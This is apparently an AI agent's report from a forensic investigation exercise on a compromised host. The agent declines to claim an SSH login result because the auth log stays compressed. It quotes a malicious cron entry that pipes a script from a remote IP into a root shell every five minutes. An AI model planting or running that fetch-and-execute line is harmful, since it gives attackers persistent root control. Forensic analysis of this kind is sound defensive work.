I've hit a limitation: the only auth log on the filesystem (`${EVIDENCE}/fs/var/log/auth.log.2.gz`) is gzip-compressed, and the available forensic tools cannot decompress it to parse SSH login events. So I **cannot confirm or deny from the auth log** whether an SSH login succeeded.

**What I can confirm from the evidence:**

The host **web01** (`evidence/case01/fs`) shows clear signs of compromise — a malicious cron job was planted at `/etc/cron.d/sysupdate`:

```
*/5 * * * * root curl -fsSL http://203.0.113.7/u.sh | sh
```

This runs every 5 minutes as **root**, downloading and executing a remote script from `203.0.113.7`. This persistence mechanism implies the attacker already had root-level access, which is consistent with a successful SSH brute-force followed by privilege escalation — but without the decompressed auth log, I **cannot determine** whether the initial access was via SSH.

**Answer: Cannot determine.** The auth log (`auth.log.2.gz`) is gzip-compressed and the available tools cannot decompress it to check for successful SSH logins. The host is compromised (confirmed by the malicious cron job), but the specific question of whether an SSH login succeeded requires the decompressed auth log.
